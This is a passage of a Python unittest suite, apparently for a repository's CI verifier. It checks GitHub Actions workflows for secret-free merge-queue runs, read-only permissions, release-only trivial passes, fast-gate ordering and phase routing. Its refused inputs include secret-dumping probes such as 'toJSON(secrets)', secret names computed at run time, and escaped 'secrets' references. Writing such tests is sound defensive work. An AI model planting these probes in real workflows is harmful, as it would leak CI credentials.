class TestMergeQueueSafety(unittest.TestCase):
    """Check 8: gate producers run under the merge queue, and every
    merge_group workflow stays secret-free, read-only, and on the PR tier."""

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.fx = WorkflowFixture(self._tmp.name)

    def tearDown(self) -> None:
        self._tmp.cleanup()

    def errors(self, content: str, *, gates: set[str] | None = None) -> list[str]:
        self.fx.workflow("gate.yml", content)
        errors: list[str] = []
        check_merge_queue(_load(self.fx.root, errors), {"gate.yml"} if gates is None else gates, errors)
        return errors

    def assertRefused(self, content: str, needle: str, **kw: object) -> None:
        errors = self.errors(content, **kw)  # type: ignore[arg-type]
        self.assertTrue(any(needle in e for e in errors), f"expected {needle!r} in {errors}")

    def test_valid_workflow_passes(self) -> None:
        self.assertEqual(self.errors(_MQ_OK), [])

    def test_gate_producer_without_merge_group_refused(self) -> None:
        self.assertRefused(_MQ_OK.replace("  merge_group:\n", ""), "does not trigger on `merge_group`")

    def test_gate_producer_without_pull_request_refused(self) -> None:
        self.assertRefused(_MQ_OK.replace("  pull_request:\n", ""), "does not trigger on `pull_request`")

    def test_missing_gate_producer_file_refused(self) -> None:
        self.assertRefused(_MQ_OK, "has no workflow file", gates={"gate.yml", "gone.yml"})

    def test_secret_reference_refused(self) -> None:
        bad = _MQ_OK.replace("run: echo full", "run: echo ${{ SECRETS.TOKEN }}")
        self.assertRefused(bad, "must be secret-free")

    def test_secrets_inherit_refused(self) -> None:
        bad = _MQ_OK + "  reuse:\n    uses: ./.github/workflows/x.yml\n    secrets: inherit\n"
        self.assertRefused(bad, "must be secret-free")

    def test_pull_request_target_touching_head_refused(self) -> None:
        bad = _MQ_OK.replace("  merge_group:\n", "  merge_group:\n  pull_request_target:\n")
        self.assertRefused(bad, "only when it runs no head code")

    def test_head_free_pull_request_target_admitted(self) -> None:
        self.assertEqual(self.errors(_PRT_OK), [])

    def test_missing_top_level_permissions_refused(self) -> None:
        bad = _MQ_OK.replace("permissions:\n  contents: read\n", "")
        self.assertRefused(bad, "must declare top-level `permissions:`")

    def test_top_level_write_scope_refused(self) -> None:
        bad = _MQ_OK.replace("  contents: read\n", "  contents: write\n", 1)
        self.assertRefused(bad, "must be read-only")

    def test_top_level_write_all_refused(self) -> None:
        bad = _MQ_OK.replace("permissions:\n  contents: read\n", "permissions: write-all\n")
        self.assertRefused(bad, "must be read-only")

    def test_job_write_scope_without_pr_only_if_refused(self) -> None:
        bad = _MQ_OK.replace("      github.event_name == 'pull_request' &&\n", "")
        self.assertRefused(bad, "holds a write scope")

    def test_job_write_scope_behind_a_disjunction_refused(self) -> None:
        bad = _MQ_OK.replace(
            "      github.event_name == 'pull_request' &&\n",
            "      github.event_name == 'pull_request' || github.event_name == 'merge_group' &&\n",
        )
        self.assertRefused(bad, "holds a write scope")

    def test_bare_pr_tier_test_refused(self) -> None:
        bad = _MQ_OK.replace(
            "(github.event_name != 'pull_request' && github.event_name != 'merge_group')",
            "github.event_name != 'pull_request'",
        )
        self.assertRefused(bad, "a merge-group run would take the full tier")

    def admin_errors(self, fname: str, content: str) -> list[str]:
        self.fx.workflow(fname, content)
        errors: list[str] = []
        check_merge_queue(_load(self.fx.root, errors), set(), errors)
        return errors

    def assertAdminRefused(self, fname: str, content: str, needle: str) -> None:
        errors = self.admin_errors(fname, content)
        self.assertTrue(any(needle in e for e in errors), f"expected {needle!r} in {errors}")

    def test_schedule_only_secret_admitted_on_a_schedule_only_workflow(self) -> None:
        self.assertEqual(self.admin_errors(_ADMIN_FILE, _admin_read()), [])

    def test_schedule_only_secret_refused_beside_any_other_trigger(self) -> None:
        refs = (
            "${{ secrets.RULESET_READ_TOKEN }}",
            "${{ secrets.ruleset_read_token }}",
            # An escape only the parser decodes still names the secret.
            '"${{ secrets.\\x52ULESET_READ_TOKEN }}"',
        )
        for extra in ("  workflow_dispatch: {}\n", "  push:\n", "  pull_request:\n", "  workflow_run:\n    workflows: [x]\n"):
            for ref in refs:
                with self.subTest(extra=extra, ref=ref):
                    self.assertAdminRefused(
                        _ADMIN_FILE, _admin_read(extra=extra, ref=ref), "only a `schedule`-only workflow may carry it"
                    )

    def test_schedule_only_secret_refused_outside_its_keyed_job(self) -> None:
        cases = (
            # The keyed file, another job.
            (_ADMIN_FILE, _admin_read(job="other")),
            # Another file, the keyed job's name.
            ("other.yml", _admin_read()),
        )
        for fname, content in cases:
            with self.subTest(fname=fname):
                self.assertAdminRefused(fname, content, "is not its keyed job")
        top = _admin_read().replace("jobs:\n", "env:\n  T: ${{ secrets.RULESET_READ_TOKEN }}\njobs:\n")
        self.assertAdminRefused(_ADMIN_FILE, top, "outside a job")

    def test_keyed_job_without_its_literal_environment_refused(self) -> None:
        for env in ("", "    environment: prod\n", "    environment:\n      name: ruleset-admin-read\n",
                    "    environment: ${{ 'ruleset-admin-read' }}\n"):
            with self.subTest(env=env):
                self.assertAdminRefused(_ADMIN_FILE, _admin_read(env=env), "must declare `environment: ruleset-admin-read`")

    def test_admin_environment_refused_in_any_other_job(self) -> None:
        free = (
            "on:\n  push:\npermissions:\n  contents: read\n"
            "jobs:\n  j:\n    runs-on: ubuntu-latest\n{env}    steps:\n      - run: echo x\n"
        )
        for env in ("    environment: ruleset-admin-read\n", "    environment: RULESET-Admin-Read\n",
                    "    environment:\n      name: ruleset-admin-read\n"):
            with self.subTest(env=env):
                self.assertAdminRefused("other.yml", free.format(env=env), "declares the admin environment")
        # The keyed job's own file, another job.
        other = _admin_read() + "  other:\n    runs-on: ubuntu-latest\n    environment: ruleset-admin-read\n    steps:\n      - run: echo x\n"
        self.assertAdminRefused(_ADMIN_FILE, other, "declares the admin environment")
        os.remove(os.path.join(self.fx.root, "workflows", _ADMIN_FILE))
        for env in ("    environment: ${{ inputs.env }}\n", "    environment:\n      name: ${{ github.head_ref }}\n",
                    "    environment: [a]\n", "    environment: {}\n"):
            with self.subTest(env=env):
                self.assertAdminRefused("other.yml", free.format(env=env), "whose name is not a literal string")
        for env in ("    environment: prod\n", "    environment:\n      name: github-pages\n      url: ${{ steps.d.outputs.u }}\n"):
            with self.subTest(env=env):
                self.assertEqual(self.admin_errors("other.yml", free.format(env=env)), [])

    def test_secret_access_admits_only_one_literal_name(self) -> None:
        wf = (
            "on:\n  push:\npermissions:\n  contents: read\n"
            "jobs:\n  j:\n    runs-on: ubuntu-latest\n    steps:\n"
            "      - run: echo x\n        if: {cond}\n        env:\n          T: {ref}\n"
        )
        for ref in ("${{ secrets.X }}", "${{ secrets['X'] }}", "${{ SECRETS.x_1 }}", "${{ (secrets).X }}",
                    "${{ format('{0}', secrets.X) }}", "\"${{ secrets['X'] }}\""):
            with self.subTest(ref=ref):
                self.assertEqual(self.admin_errors("other.yml", wf.format(cond="success()", ref=ref)), [])
        refused = (
            # A name computed at run time: the probe that reaches any secret.
            ("${{ secrets[github.event.workflow_run.head_branch] }}", "not one literal"),
            ("${{ secrets[format('RULESET_{0}', 'READ_TOKEN')] }}", "not one literal"),
            ("${{ secrets[inputs.name] }}", "not one literal"),
            ("${{ secrets['RULESET' || 'X'] }}", "not one literal"),
            ("${{ secrets[1] }}", "not one literal"),
            ("${{ secrets['not a name'] }}", "not one literal"),
            ("${{ secrets.X-Y }}", "not one literal"),
            ("${{ secrets.* }}", "not one literal"),
            ("${{ secrets[*] }}", "not one literal"),
            # The whole context.
            ("${{ toJSON(secrets) }}", "the whole `secrets` context"),
            ("${{ (secrets) }}", "the whole `secrets` context"),
            ("${{ fromJSON(toJSON(Secrets)).X }}", "the whole `secrets` context"),
            ("${{ secrets.X.Y }}", "a path deeper than one secret name"),
            # Outside the grammar (GitHub strings are single-quoted).
            ('\'${{ secrets["X"] }}\'', "outside the expression grammar"),
            ("${{ secrets.X", "outside the expression grammar"),
            # An escape only the parser decodes.
            ('"${{ \\x73ecrets[github.head_ref] }}"', "not one literal"),
        )
        for ref, needle in refused:
            with self.subTest(ref=ref):
                self.assertAdminRefused("other.yml", wf.format(cond="success()", ref=ref), needle)
        # A bare `if:` is an expression without `${{ }}`.
        for cond, needle in (("secrets[github.head_ref] != ''", "not one literal"),
                             ("toJSON(secrets) != ''", "the whole `secrets` context"),
                             ('secrets["X"]', "outside the expression grammar")):
            with self.subTest(cond=cond):
                self.assertAdminRefused("other.yml", wf.format(cond=json.dumps(cond), ref="x"), needle)
        # A key is scanned too.
        keyed = wf.format(cond="success()", ref="x").replace("          T: x\n", "          ${{ toJSON(secrets) }}: x\n")
        self.assertAdminRefused("other.yml", keyed, "the whole `secrets` context")

    def test_secrets_block_must_name_each_secret(self) -> None:
        call = (
            "on:\n  push:\npermissions:\n  contents: read\n"
            "jobs:\n  reuse:\n    uses: ./.github/workflows/x.yml\n    secrets: {v}\n"
        )
        for v in ("inherit", "INHERIT", "''", "null", "[a]", "${{ secrets }}"):
            with self.subTest(v=v):
                self.assertAdminRefused("other.yml", call.format(v=v), "forwards secrets no name scan sees")
        self.assertEqual(self.admin_errors("other.yml", call.format(v="{T: '${{ secrets.X }}'}")), [])

    def test_non_gate_workflow_without_merge_group_is_not_checked(self) -> None:
        bad = _MQ_OK.replace("  merge_group:\n", "").replace("run: echo full", "run: echo ${{ secrets.X }}")
        self.assertEqual(self.errors(bad, gates=set()), [])

    def test_hex_escaped_secrets_refused(self) -> None:
        bad = _MQ_OK.replace("run: echo full", 'run: "echo ${{ \\x73ecrets.TOKEN }}"')
        self.assertRefused(bad, "must be secret-free")

    def test_unicode_escaped_secrets_refused(self) -> None:
        bad = _MQ_OK.replace("run: echo full", 'run: "echo ${{ \\u0073ecrets.TOKEN }}"')
        self.assertRefused(bad, "must be secret-free")

    def test_escaped_secrets_key_refused(self) -> None:
        bad = _MQ_OK + '  reuse:\n    uses: ./.github/workflows/x.yml\n    "\\x73ecrets": inherit\n'
        self.assertRefused(bad, "must be secret-free")

    def test_job_write_scope_under_negation_refused(self) -> None:
        bad = _MQ_OK.replace(
            "      github.event_name == 'pull_request' &&\n",
            "      !(always() && github.event_name == 'pull_request' && always()) &&\n",
        )
        self.assertRefused(bad, "holds a write scope")

    def test_job_write_scope_inside_nested_group_refused(self) -> None:
        bad = _MQ_OK.replace(
            "      github.event_name == 'pull_request' &&\n",
            "      (github.event_name == 'pull_request' && always()) == false &&\n",
        )
        self.assertRefused(bad, "holds a write scope")

    def test_job_write_scope_with_pr_test_in_string_literal_refused(self) -> None:
        bad = _MQ_OK.replace(
            "      github.event_name == 'pull_request' &&\n",
            "      contains('x && github.event_name == ''pull_request'' && y', 'x') &&\n",
        )
        self.assertRefused(bad, "holds a write scope")

    def test_job_write_scope_with_unbalanced_parens_refused(self) -> None:
        bad = _MQ_OK.replace(
            "      github.event_name == 'pull_request' &&\n",
            "      github.event_name == 'pull_request' && ( &&\n",
        )
        self.assertRefused(bad, "holds a write scope")

    def test_job_write_scope_in_expression_wrapper_passes(self) -> None:
        ok = _MQ_OK.replace(
            "    if: >-\n      failure() &&\n      github.event_name == 'pull_request' &&\n",
            "    if: ${{ failure() && github.event_name == 'pull_request' &&\n",
        ).replace(
            "      github.event.pull_request.head.repo.full_name == github.repository\n",
            "      github.event.pull_request.head.repo.full_name == github.repository }}\n",
        )
        self.assertNotEqual(ok, _MQ_OK)
        self.assertEqual(self.errors(ok), [])

    def test_job_write_scope_with_trailing_partial_expression_refused(self) -> None:
        bad = _MQ_OK.replace(
            "      github.event.pull_request.head.repo.full_name == github.repository\n",
            "      ${{ true }}\n",
        )
        self.assertNotEqual(bad, _MQ_OK)
        self.assertRefused(bad, "holds a write scope")

    def test_job_write_scope_with_split_partial_expressions_refused(self) -> None:
        bad = _MQ_OK.replace(
            "      failure() &&\n",
            "      ${{ always() }} &&\n",
        ).replace(
            "      github.event.pull_request.head.repo.full_name == github.repository\n",
            "      ${{ true }}\n",
        )
        self.assertNotEqual(bad, _MQ_OK)
        self.assertRefused(bad, "holds a write scope")

    def test_job_write_all_refused(self) -> None:
        bad = _MQ_OK.replace("    permissions:\n      actions: write\n", "    permissions: write-all\n").replace(
            "      github.event_name == 'pull_request' &&\n", ""
        )
        self.assertRefused(bad, "holds a write scope")

    def test_list_form_on_without_merge_group_refused(self) -> None:
        bad = _MQ_OK.replace(
            "on:\n  push:\n    branches: [main]\n  pull_request:\n  merge_group:\n", "on: [push, pull_request]\n"
        )
        self.assertRefused(bad, "does not trigger on `merge_group`")

    def test_reversed_bare_pr_tier_test_refused(self) -> None:
        bad = _MQ_OK.replace(
            "(github.event_name != 'pull_request' && github.event_name != 'merge_group')",
            "'pull_request' != github.event_name",
        )
        self.assertRefused(bad, "a merge-group run would take the full tier")

    def test_unrecognised_on_shape_refused(self) -> None:
        bad = _MQ_OK.replace("on:\n  push:\n    branches: [main]\n  pull_request:\n  merge_group:\n", "on: 3\n")
        self.assertRefused(bad, "`on:` is not")


_RO_OK = """\
on: [pull_request, merge_group]
permissions:
  contents: read
jobs:
  changes:
    runs-on: ubuntu-latest
    steps:
      - run: echo classify
  heavy:
    name: heavy (${{ matrix.os }})
    strategy:
      matrix:
        os: [linux]
    runs-on: ubuntu-latest
    needs: [changes]
    if: >-
      needs.changes.outputs.code == 'true'
      || needs.changes.outputs.release_only == 'true'
    steps:
      - name: Release-only diff - trivial pass
        if: needs.changes.outputs.release_only == 'true'
        run: echo "release-only diff; trivial pass, not a skip."
      - if: needs.changes.outputs.release_only != 'true'
        run: cargo build
"""

_RO_SKIP_IF = (
    "    if: >-\n"
    "      needs.changes.outputs.code == 'true'\n"
    "      || needs.changes.outputs.release_only == 'true'\n"
)


class TestReleaseOnlySkipAsPass(unittest.TestCase):
    """Check 9: a gate producer never skips on `release_only`; it runs and
    reports the release-only pass through an executed step."""

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.fx = WorkflowFixture(self._tmp.name)

    def tearDown(self) -> None:
        self._tmp.cleanup()

    def errors(self, content: str, *, gates: set[str] | None = None) -> list[str]:
        self.fx.workflow("gate.yml", content)
        errors: list[str] = []
        check_release_only_skips(_load(self.fx.root, errors), {"heavy (linux)"} if gates is None else gates, errors)
        return errors

    def assertRefused(self, content: str, needle: str) -> None:
        errors = self.errors(content)
        self.assertTrue(any(needle in e for e in errors), f"expected {needle!r} in {errors}")

    def with_if(self, cond: str) -> str:
        assert _RO_SKIP_IF in _RO_OK
        return _RO_OK.replace(_RO_SKIP_IF, f"    if: {cond}\n")

    def test_genuine_trivial_pass_passes(self) -> None:
        self.assertEqual(self.errors(_RO_OK), [])

    def test_no_release_only_mention_with_unconditional_step_passes(self) -> None:
        ok = self.with_if("needs.changes.outputs.code == 'true'").replace(
            "      - if: needs.changes.outputs.release_only != 'true'\n        run: cargo build\n",
            "      - run: cargo build\n",
        )
        self.assertEqual(self.errors(ok), [])

    def test_all_steps_conditional_without_release_only_disjunct_refused(self) -> None:
        bad = self.with_if("needs.changes.outputs.code == 'true'").replace(
            "needs.changes.outputs.release_only", "matrix.os"
        )
        self.assertNotIn("release_only", bad.split("jobs:")[1].split("heavy:")[1])
        self.assertRefused(bad, "every step carries an `if:`")

    def test_step_level_only_release_only_skip_refused(self) -> None:
        bad = self.with_if("needs.changes.outputs.code == 'true'").replace(
            "      - name: Release-only diff - trivial pass\n"
            "        if: needs.changes.outputs.release_only == 'true'\n"
            "        run: echo \"release-only diff; trivial pass, not a skip.\"\n",
            "",
        )
        self.assertRefused(bad, "every step carries an `if:`")

    def test_release_only_case_variant_refused(self) -> None:
        bad = self.with_if(
            "(needs.changes.outputs.code == 'true') && needs.Changes.outputs.RELEASE_ONLY != 'true'"
        )
        self.assertRefused(bad, "may name `release_only` only as one top-level")

    def test_bracket_release_only_refused(self) -> None:
        bad = self.with_if(
            "(needs.changes.outputs.code == 'true') && needs.changes.outputs['release_only'] != 'true'"
        )
        self.assertRefused(bad, "may name `release_only` only as one top-level")

    def test_reexported_release_only_output_refused(self) -> None:
        aliased = _RO_OK.replace(
            "  changes:\n    runs-on: ubuntu-latest\n",
            "  changes:\n    runs-on: ubuntu-latest\n"
            "    outputs:\n      skip_heavy: ${{ steps.release.outputs.release_only }}\n",
        ).replace(
            "  heavy:\n",
            "  relay:\n    runs-on: ubuntu-latest\n    needs: [changes]\n"
            "    outputs:\n      quiet: ${{ needs.changes.outputs.Skip_Heavy }}\n"
            "    steps:\n      - run: echo relay\n"
            "  heavy:\n",
        )
        self.assertNotEqual(aliased, _RO_OK)
        for skip in ("needs.changes.outputs.skip_heavy", "needs.relay.outputs.quiet"):
            bad = aliased.replace(_RO_SKIP_IF, f"    if: (needs.changes.outputs.code == 'true') && {skip} != 'true'\n")
            self.assertRefused(bad, "may name `release_only` only as one top-level")

    def test_non_gate_job_may_skip(self) -> None:
        bad = self.with_if("needs.changes.outputs.release_only != 'true'")
        self.assertEqual(self.errors(bad, gates={"other"}), [])

    def test_release_only_skip_conjunct_refused(self) -> None:
        bad = self.with_if(
            "(needs.changes.outputs.code == 'true') && needs.changes.outputs.release_only != 'true'"
        )
        self.assertRefused(bad, "may name `release_only` only as one top-level")

    def test_release_only_skip_on_matrix_leg_refused(self) -> None:
        bad = self.with_if("needs.changes.outputs.release_only != 'true'")
        self.assertRefused(bad, "gate producer job 'heavy'")

    def test_negated_release_only_refused(self) -> None:
        bad = self.with_if("${{ !(needs.changes.outputs.release_only == 'true') }}")
        self.assertRefused(bad, "may name `release_only` only as one top-level")

    def test_release_only_disjunct_nested_under_conjunct_refused(self) -> None:
        bad = self.with_if(
            "(needs.changes.outputs.code == 'true' || needs.changes.outputs.release_only == 'true') && always()"
        )
        self.assertRefused(bad, "may name `release_only` only as one top-level")

    def test_second_release_only_mention_refused(self) -> None:
        bad = self.with_if(
            "needs.changes.outputs.release_only == 'true' || "
            "(needs.changes.outputs.code == 'true' && needs.changes.outputs.release_only != 'true')"
        )
        self.assertRefused(bad, "may name `release_only` only as one top-level")

    def test_unbalanced_if_refused(self) -> None:
        bad = self.with_if("(needs.changes.outputs.code == 'true' || needs.changes.outputs.release_only == 'true'")
        self.assertRefused(bad, "may name `release_only` only as one top-level")

    def test_partial_expression_wrapper_refused(self) -> None:
        bad = self.with_if(
            "x ${{ needs.changes.outputs.code == 'true' }} || needs.changes.outputs.release_only == 'true'"
        )
        self.assertRefused(bad, "may name `release_only` only as one top-level")

    def test_missing_trivial_pass_step_refused(self) -> None:
        bad = _RO_OK.replace(
            "      - name: Release-only diff - trivial pass\n"
            "        if: needs.changes.outputs.release_only == 'true'\n"
            "        run: echo \"release-only diff; trivial pass, not a skip.\"\n",
            "",
        )
        self.assertRefused(bad, "first step is not the trivial-pass")

    def test_trivial_pass_step_not_first_refused(self) -> None:
        bad = _RO_OK.replace(
            "    steps:\n", "    steps:\n      - if: needs.changes.outputs.release_only != 'true'\n        run: make\n"
        )
        self.assertRefused(bad, "first step is not the trivial-pass")

    def test_trivial_pass_step_without_run_refused(self) -> None:
        bad = _RO_OK.replace(
            "        run: echo \"release-only diff; trivial pass, not a skip.\"\n",
            "        uses: actions/checkout@v7\n",
        )
        self.assertRefused(bad, "first step is not the trivial-pass")

    def test_trivial_pass_step_on_wrong_condition_refused(self) -> None:
        bad = _RO_OK.replace(
            "      - name: Release-only diff - trivial pass\n        if: needs.changes.outputs.release_only == 'true'\n",
            "      - name: Release-only diff - trivial pass\n        if: needs.changes.outputs.code == 'true'\n",
        )
        self.assertRefused(bad, "first step is not the trivial-pass")


_FG_OK = textwrap.dedent(
    """\
    on: [pull_request]
    jobs:
      changes:
        runs-on: ubuntu-latest
        steps: [{run: "true"}]
      fmt:
        runs-on: ubuntu-latest
        steps: [{run: "true"}]
      clippy:
        needs: changes
        runs-on: ubuntu-latest
        steps: [{run: "true"}]
      manifest-lock-consistency:
        runs-on: ubuntu-latest
        steps: [{run: "true"}]
      panic-scan:
        runs-on: ubuntu-latest
        steps: [{run: "true"}]
      test-prep:
        needs: changes
        runs-on: ubuntu-latest
        steps: [{run: "true"}]
      test-run:
        needs: [test-prep, fmt, clippy, manifest-lock-consistency, panic-scan]
        runs-on: ubuntu-latest
        strategy: {matrix: {shard: [1, 2]}}
        steps:
          - uses: actions/download-artifact@v7
            with: {name: nextest-archive}
      e2e:
        needs: [changes, test-prep, fmt, clippy, manifest-lock-consistency, panic-scan]
        if: needs.changes.outputs.code == 'true'
        runs-on: ubuntu-latest
        strategy: {matrix: {shard: [1, 2]}}
        steps:
          - uses: actions/download-artifact@v7
            with: {name: nextest-archive}
    """
)
_FG_GATES = {"fmt", "clippy", "manifest-lock-consistency", "panic-scan"}


class TestFastGateFirst(unittest.TestCase):
    """Check 10: no heavy test shard starts behind a red fast deterministic gate."""

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.root = self._tmp.name

    def tearDown(self) -> None:
        self._tmp.cleanup()

    def errors(self, content: str, *, gates: set[str] = _FG_GATES) -> list[str]:
        _write(os.path.join(self.root, "workflows", "ci.yml"), content)
        errors: list[str] = []
        check_fast_gate_first(_load(self.root, errors), gates, errors)
        return errors

    def assertRefused(self, content: str, needle: str, **kw: object) -> None:
        errors = self.errors(content, **kw)  # type: ignore[arg-type]
        self.assertTrue(any(needle in e for e in errors), f"expected {needle!r} in {errors}")

    def test_valid_workflow_passes(self) -> None:
        self.assertEqual(self.errors(_FG_OK), [])

    def test_repo_ci_yml_passes(self) -> None:
        errors: list[str] = []
        check_fast_gate_first(_load(verify_manifest.REPO_ROOT, errors), _FG_GATES, errors)
        self.assertEqual(errors, [])

    def test_heavy_shard_missing_a_fast_gate_refused(self) -> None:
        for gate in sorted(_FG_GATES):
            bad = _FG_OK.replace(
                "needs: [test-prep, fmt, clippy, manifest-lock-consistency, panic-scan]",
                "needs: [test-prep, " + ", ".join(g for g in ("fmt", "clippy", "manifest-lock-consistency", "panic-scan") if g != gate) + "]",
            )
            self.assertRefused(bad, f"'test-run' does not `needs:` fast gate(s) ['{gate}']")

    def test_new_heavy_shard_without_fast_gates_refused(self) -> None:
        bad = _FG_OK + textwrap.indent(
            textwrap.dedent(
                """\
                seal-extra:
                  needs: test-prep
                  runs-on: ubuntu-latest
                  strategy: {matrix: {shard: [1]}}
                  steps:
                    - uses: actions/download-artifact@v7
                      with: {name: nextest-archive}
                """
            ),
            "  ",
        )
        self.assertRefused(bad, "'seal-extra' does not `needs:`")

    def test_bare_string_needs_refused(self) -> None:
        bad = _FG_OK.replace(
            "needs: [test-prep, fmt, clippy, manifest-lock-consistency, panic-scan]", "needs: test-prep"
        )
        self.assertRefused(bad, "'test-run' does not `needs:`")

    def test_status_function_if_refused(self) -> None:
        for fn in ("always()", "failure()", "'!cancelled()'", "ALWAYS ()", "${{ always() }}"):
            bad = _FG_OK.replace("if: needs.changes.outputs.code == 'true'", f"if: {fn}")
            self.assertRefused(bad, "calls a status function")

    def test_non_string_if_refused(self) -> None:
        bad = _FG_OK.replace("if: needs.changes.outputs.code == 'true'", "if: true")
        self.assertRefused(bad, "calls a status function")

    def test_anchor_lost_to_derivation_refused(self) -> None:
        bad = _FG_OK.replace("with: {name: nextest-archive}", "with: {name: other}", 1)
        self.assertRefused(bad, "'test-run' is not a matrix job")

    def test_missing_fast_gate_job_refused(self) -> None:
        bad = _FG_OK.replace("  panic-scan:\n    runs-on: ubuntu-latest\n    steps: [{run: \"true\"}]\n", "")
        self.assertNotEqual(bad, _FG_OK)
        self.assertRefused(bad, "fast gate 'panic-scan' is not a job")

    def test_fast_gate_not_a_manifest_gate_refused(self) -> None:
        self.assertRefused(_FG_OK, "is not a manifest `gate`", gates=_FG_GATES - {"clippy"})

    def test_fast_gate_with_heavy_need_refused(self) -> None:
        bad = _FG_OK.replace("  clippy:\n    needs: changes\n", "  clippy:\n    needs: [changes, test-prep]\n")
        self.assertNotEqual(bad, _FG_OK)
        self.assertRefused(bad, "fast gate 'clippy' needs ['test-prep']")

    def test_matrix_fast_gate_refused(self) -> None:
        bad = _FG_OK.replace("  fmt:\n    runs-on: ubuntu-latest\n", "  fmt:\n    runs-on: ubuntu-latest\n    strategy: {matrix: {x: [1]}}\n")
        self.assertNotEqual(bad, _FG_OK)
        self.assertRefused(bad, "fast gate 'fmt' has a `strategy:`")

    def test_malformed_needs_refused(self) -> None:
        bad = _FG_OK.replace(
            "needs: [test-prep, fmt, clippy, manifest-lock-consistency, panic-scan]", "needs: {a: b}"
        )
        self.assertRefused(bad, "job 'test-run' needs:")
        self.assertRefused(bad, "[NEEDS_NOT_LIST]")

    def test_unreadable_workflow_refused(self) -> None:
        self.assertRefused("jobs: [", "[YAML_INVALID]")
        self.assertRefused("jobs: [", "check 10: ci.yml is not a loaded workflow")

    def test_missing_workflow_refused(self) -> None:
        errors: list[str] = []
        check_fast_gate_first(_load(self.root, errors), _FG_GATES, errors)
        self.assertTrue(any("check 10: ci.yml is not a loaded workflow" in e for e in errors), errors)


# A head-free pull_request_target + merge_group workflow: the shape
# `trust-root-diff.yml` takes (the live file is proven in `TestPullRequestTarget`).
_PRT_OK = """\
name: prt
on:
  pull_request_target:
    types: [opened, synchronize]
  merge_group:
permissions:
  contents: read
  pull-requests: read
jobs:
  check:
    name: check
    runs-on: ubuntu-latest
    steps:
      - name: Decide
        env:
          GH_TOKEN: ${{ github.token }}
        run: |
          set -euo pipefail
          gh api "repos/$GITHUB_REPOSITORY/contents/x?ref=$GITHUB_SHA" > "$RUNNER_TEMP/x"
          python3 "$RUNNER_TEMP/x"
"""


check_phase_routing = verify_manifest.check_phase_routing

_PH_CHECKOUT = (
    "      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7\n"
    "        with:\n"
    "          persist-credentials: false\n"
    "          sparse-checkout: .github/actions/phase-verdict\n"
)


def _ph_verdict(needs: list[str], phase: str, scope: str) -> str:
    pairs = "".join(f"            {n}=${{{{ needs.{n}.result }}}}\n" for n in needs)
    return (
        "      - name: Judge the aggregated jobs\n"
        "        uses: ./.github/actions/phase-verdict\n"
        "        with:\n"
        "          results: >-\n"
        f"{pairs}"
        f"          phase: {phase}\n"
        f"          tier: ${{{{ needs.changes.outputs.{phase} }}}}\n"
        f"          scope: ${{{{ needs.changes.outputs.{scope} }}}}\n"
    )


# A routed workflow holding one job of every phase, each phase-11/12 job
# behind its own phase verdict. Every refusal below is one edit of it.
_PH_OK = (
    "on:\n  push:\n    branches: [main]\n  pull_request:\n  merge_group:\n  workflow_dispatch:\n"
    "permissions:\n  contents: read\n"
    "jobs:\n"
    "  changes:\n"
    "    runs-on: ubuntu-latest\n"
    "    outputs:\n"
    "      cheap: ${{ github.event_name != 'push' }}\n"
    "      tests: ${{ github.event_name != 'pull_request' && github.event_name != 'push' }}\n"
    "      post_merge: ${{ github.event_name != 'pull_request' && github.event_name != 'merge_group' }}\n"
    "      code: ${{ steps.classify.outputs.code != 'false' }}\n"
    "      release_only: ${{ steps.release.outputs.release_only == 'true' }}\n"
    "    steps:\n      - run: echo classify\n"
    "  guard:\n"
    "    runs-on: ubuntu-latest\n"
    "    steps:\n      - run: echo guard\n"
    "  fmt:\n"
    "    runs-on: ubuntu-latest\n"
    "    needs: changes\n"
    "    if: needs.changes.outputs.cheap == 'true'\n"
    "    steps:\n      - run: echo fmt\n"
    "  floor:\n"
    "    runs-on: ubuntu-latest\n"
    "    needs: [changes, fmt]\n"
    "    if: (needs.changes.outputs.cheap == 'true' && needs.changes.outputs.code == 'true') || needs.changes.outputs.release_only == 'true'\n"
    "    steps:\n      - run: echo floor\n"
    "  test-run:\n"
    "    runs-on: ubuntu-latest\n"
    "    needs: [changes, fmt, guard]\n"
    "    if: needs.changes.outputs.tests == 'true' && needs.changes.outputs.code == 'true'\n"
    "    steps:\n      - run: echo test\n"
    "  test:\n"
    "    runs-on: ubuntu-latest\n"
    "    needs: [changes, test-run]\n"
    "    if: always()\n"
    "    steps:\n"
    + _PH_CHECKOUT
    + _ph_verdict(["changes", "test-run"], "tests", "code")
    + "  asan:\n"
    "    runs-on: ubuntu-latest\n"
    "    needs: changes\n"
    "    if: needs.changes.outputs.post_merge == 'true' && needs.changes.outputs.code == 'true'\n"
    "    steps:\n      - run: echo asan\n"
    "  asan-all:\n"
    "    runs-on: ubuntu-latest\n"
    "    needs: [changes, asan]\n"
    "    if: always()\n"
    "    steps:\n"
    + _PH_CHECKOUT
    + _ph_verdict(["changes", "asan"], "post_merge", "code")
    + "      - name: Extra proof\n"
    "        if: needs.asan.result == 'success'\n"
    "        run: echo proof\n"
    "  cancel:\n"
    "    runs-on: ubuntu-latest\n"
    "    needs: [fmt, guard]\n"
    "    if: failure() && github.event_name == 'pull_request'\n"
    "    steps:\n      - run: echo cancel\n"
)
_PH_GATES = frozenset({"fmt", "test", "asan-all", "guard", "changes"})


class TestPhaseRouting(unittest.TestCase):
    """Check 11: each routed job runs in exactly one phase, and a required
    context over a merge-queue or post-merge job is a fail-closed verdict."""

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.root = self._tmp.name

    def tearDown(self) -> None:
        self._tmp.cleanup()

    def errors(self, content: str, *, gates: frozenset[str] = _PH_GATES) -> list[str]:
        _write(os.path.join(self.root, "workflows", "ci.yml"), content)
        errors: list[str] = []
        check_phase_routing(_load(self.root, errors), set(gates), errors)
        return errors

    def assertRefused(self, old: str, new: str, needle: str, **kw: object) -> None:
        self.assertIn(old, _PH_OK, "the edit must apply to the valid fixture")
        errors = self.errors(_PH_OK.replace(old, new, 1), **kw)  # type: ignore[arg-type]
        self.assertTrue(any(needle in e for e in errors), f"expected {needle!r} in {errors}")

    def test_valid_workflow_passes(self) -> None:
        self.assertEqual(self.errors(_PH_OK), [])

    def test_repo_workflows_pass(self) -> None:
        gates = {
            str(e["context"]) for e in verify_manifest.load_manifest()["checks"] if e.get("disposition") == "gate"
        }
        errors: list[str] = []
